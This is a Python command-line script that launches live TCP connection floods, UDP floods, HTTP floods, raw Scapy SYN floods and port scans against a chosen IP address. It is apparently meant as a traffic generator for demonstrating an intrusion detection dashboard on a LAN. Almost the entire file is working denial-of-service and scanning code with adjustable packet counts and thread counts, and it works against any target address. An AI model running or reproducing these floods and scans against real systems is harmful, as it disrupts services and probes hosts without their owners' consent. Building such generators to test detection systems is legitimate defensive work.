#!/usr/bin/env python3
"""Cross-Platform Live Attack Generator for XRL-IDARS (Windows + Linux + macOS).

Run this script from a SECOND laptop on the same Wi-Fi/LAN (or locally) to launch
a real live DDoS, TCP SYN/Connection Flood, UDP Flood, HTTP Flood, or Port Scan
against the XRL-IDARS defender laptop.

Works out-of-the-box on BOTH Windows and Linux using pure Python sockets (no Npcap
or root required for ddos / http_flood / udp_flood / port_scan), and optionally uses
Scapy raw frames for spoofed/half-open SYN floods when --raw is specified.

Examples (run on the attacking laptop):
  python scripts/live_terminal_attack.py --target 192.168.1.25 --type ddos
  python scripts/live_terminal_attack.py --target 192.168.1.25 --type udp_flood
  python scripts/live_terminal_attack.py --target 192.168.1.25 --type http_flood --port 8000
  python scripts/live_terminal_attack.py --target 192.168.1.25 --type port_scan
  python scripts/live_terminal_attack.py --target 192.168.1.25 --type syn_flood --raw
"""

from __future__ import annotations

import argparse
import concurrent.futures
import socket
import sys
import time


def _detect_local_ip(target_ip: str | None = None) -> str:
    for probe in ((target_ip or "8.8.8.8", 80), ("8.8.8.8", 80)):
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
                s.connect(probe)
                ip = str(s.getsockname()[0])
                if ip and not ip.startswith("127."):
                    return ip
        except OSError:
            continue
    return "127.0.0.1"


def _tcp_connect_flood(target_ip: str, port: int, count: int, workers: int) -> tuple[int, int]:
    """Rapid multi-flow TCP/HTTP connection flood (triggers RULE-DDOS-FLOOD + XGBoost + DQN)."""
    payload = (
        f"GET /?ddos_probe=1 HTTP/1.1\r\nHost: {target_ip}\r\n"
        f"User-Agent: XRL-IDARS-StressTest/1.0\r\nConnection: close\r\n\r\n"
    ).encode("ascii")

    sent = 0
    connected = 0

    def _one(_idx: int) -> bool:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.35)
        try:
            s.connect((target_ip, port))
            try:
                s.sendall(payload)
            except OSError:
                pass
            return True
        except OSError:
            return False
        finally:
            try:
                s.close()
            except OSError:
                pass

    with concurrent.futures.ThreadPoolExecutor(max_workers=max(1, workers)) as pool:
        for ok in pool.map(_one, range(count)):
            sent += 1
            if ok:
                connected += 1
    return sent, connected


def _udp_flood(target_ip: str, port: int, count: int, payload_bytes: int = 512) -> int:
    """Multi-port volumetric UDP flood (works on Windows & Linux without admin)."""
    payload = b"XRLIDS_UDP_FLOOD_" + (b"A" * max(16, payload_bytes - 17))
    sockets = [socket.socket(socket.AF_INET, socket.SOCK_DGRAM) for _ in range(20)]
    sent = 0
    try:
        for i in range(count):
            sock = sockets[i % len(sockets)]
            try:
                sock.sendto(payload, (target_ip, port))
                sent += 1
            except OSError:
                pass
            if i % 25 == 0:
                time.sleep(0.002)
    finally:
        for s in sockets:
            try:
                s.close()
            except OSError:
                pass
    return sent


def _port_scan(target_ip: str, ports: list[int], workers: int = 16) -> int:
    """Vertical TCP SYN/connect port scan across distinct ports (triggers RULE-PORT-SCAN-MULTI-FLOW)."""
    def _probe(p: int) -> None:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.25)
        try:
            s.connect_ex((target_ip, p))
        except OSError:
            pass
        finally:
            try:
                s.close()
            except OSError:
                pass

    with concurrent.futures.ThreadPoolExecutor(max_workers=max(1, workers)) as pool:
        list(pool.map(_probe, ports))
    return len(ports)


def _raw_syn_flood(target_ip: str, port: int, count: int, iface: str | None) -> int:
    """Raw Scapy TCP SYN flood (requires root on Linux or Admin + Npcap on Windows)."""
    try:
        from scapy.all import IP, TCP, send  # type: ignore[import-untyped]
    except ImportError as exc:
        raise RuntimeError("Scapy is required for --raw mode; omit --raw for standard socket flood.") from exc

    pkts = [
        IP(dst=target_ip) / TCP(sport=40000 + (i % 15000), dport=port, flags="S", seq=1000 + i * 64)
        for i in range(count)
    ]
    kwargs = {"verbose": False}
    if iface:
        kwargs["iface"] = iface
    send(pkts, **kwargs)
    return len(pkts)


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Cross-platform live attack generator (Windows/Linux) for XRL-IDARS SOC demonstration"
    )
    parser.add_argument(
        "--target",
        required=True,
        help="Defender laptop LAN IP address shown in the XRL-IDARS dashboard (e.g. 192.168.1.25)",
    )
    parser.add_argument(
        "--type",
        choices=["ddos", "syn_flood", "udp_flood", "http_flood", "port_scan", "syn_burst", "http_burst"],
        default="ddos",
        help="Attack type (default: ddos)",
    )
    parser.add_argument("--port", type=int, default=80, help="Target port (default: 80; use 8000 or 9999 as needed)")
    parser.add_argument("--count", type=int, default=None, help="Override packet/connection count")
    parser.add_argument("--workers", type=int, default=24, help="Concurrent threads for flood attacks (default: 24)")
    parser.add_argument("--raw", action="store_true", help="Use Scapy raw L3 SYN packets (needs root/Admin+Npcap)")
    parser.add_argument("--iface", default=None, help="Optional network interface name for --raw mode")
    args = parser.parse_args()

    local_ip = _detect_local_ip(args.target)
    atk = args.type
    if atk == "syn_burst":
        atk = "syn_flood"
    elif atk == "http_burst":
        atk = "http_flood"

    print("=" * 72)
    print("  XRL-IDARS Cross-Platform Live Attack Generator (Windows & Linux)")
    print(f"  Platform      : {sys.platform}")
    print(f"  Attacker IP   : {local_ip}")
    print(f"  Defender IP   : {args.target}:{args.port}")
    print(f"  Attack Profile: {atk.upper()}{' (RAW SCAPY)' if args.raw else ' (STANDARD SOCKETS)'}")
    print("=" * 72)

    t0 = time.perf_counter()
    if atk == "ddos":
        # Combined multi-vector DDoS: rapid TCP connection flood + UDP burst
        n_tcp = args.count or 80
        n_udp = max(300, (args.count or 350))
        print(f"[1/2] Launching TCP connection flood ({n_tcp} rapid flows -> {args.target}:{args.port})...")
        sent_tcp, conn_tcp = _tcp_connect_flood(args.target, args.port, n_tcp, args.workers)
        print(f"      TCP flood sent={sent_tcp} (handshakes={conn_tcp})")
        print(f"[2/2] Launching multi-port UDP flood ({n_udp} packets -> {args.target}:{args.port})...")
        sent_udp = _udp_flood(args.target, args.port, n_udp)
        print(f"      UDP flood sent={sent_udp} packets")
    elif atk == "syn_flood":
        n_pkts = args.count or 80
        if args.raw:
            sent = _raw_syn_flood(args.target, args.port, n_pkts, args.iface)
            print(f"Sent {sent} raw TCP SYN packets -> {args.target}:{args.port}")
        else:
            # Non-blocking rapid SYN attempts across ephemeral ports to a closed/filtered or open port
            sent, conn = _tcp_connect_flood(args.target, args.port, n_pkts, args.workers)
            print(f"Sent {sent} rapid TCP SYN/connect attempts -> {args.target}:{args.port} (connected={conn})")
    elif atk == "http_flood":
        n_req = args.count or 100
        sent, conn = _tcp_connect_flood(args.target, args.port, n_req, args.workers)
        print(f"Sent {sent} rapid HTTP/TCP flood connections -> {args.target}:{args.port} (connected={conn})")
    elif atk == "udp_flood":
        n_udp = args.count or 400
        sent = _udp_flood(args.target, args.port, n_udp)
        print(f"Sent {sent} UDP flood packets across 20 ephemeral ports -> {args.target}:{args.port}")
    elif atk == "port_scan":
        ports = [
            21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445,
            1433, 3306, 3389, 5432, 5900, 6379, 8000, 8080, 8443, 9000, 9200, 27017,
        ]
        if args.count:
            ports = list(range(20, 20 + max(10, args.count)))
        scanned = _port_scan(args.target, ports, args.workers)
        print(f"Probed {scanned} TCP ports on {args.target}")

    elapsed = time.perf_counter() - t0
    print(f"\nCompleted in {elapsed:.2f}s.")
    print("Check the defender XRL-IDARS Dashboard -> Attack detected + TreeSHAP + Dueling DQN RL response!")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
